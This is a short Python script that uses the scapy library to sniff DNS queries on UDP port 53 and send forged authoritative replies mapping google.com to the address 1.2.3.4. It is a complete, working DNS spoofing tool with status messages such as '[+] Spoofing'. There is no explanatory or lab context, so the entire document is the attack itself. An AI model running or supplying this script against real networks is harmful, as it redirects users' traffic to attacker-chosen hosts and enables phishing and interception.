#!/usr/bin/env python3
from scapy.all import *

FAKE_IP = "1.2.3.4"

TARGET_DOMAINS = {
    "google.com.": FAKE_IP,
}

def dns_responder(pkt):
    if not (pkt.haslayer(DNS) and pkt[DNS].qr == 0):
        return

    qname = pkt[DNS].qd.qname.decode()

    if qname not in TARGET_DOMAINS:
        return

    spoofed_ip = TARGET_DOMAINS[qname]
    print(f"[+] Spoofing {qname} -> {spoofed_ip}")

    response = (
        IP(dst=pkt[IP].src, src=pkt[IP].dst) /
        UDP(dport=pkt[UDP].sport, sport=53) /
        DNS(
            id=pkt[DNS].id,
            qr=1,
            aa=1,
            qd=pkt[DNS].qd,
            an=DNSRR(rrname=qname, ttl=10, rdata=spoofed_ip)
        )
    )

    send(response, verbose=0)

print("[*] DNS Spoofing running...")

sniff(filter="udp port 53", prn=dns_responder, store=0)	
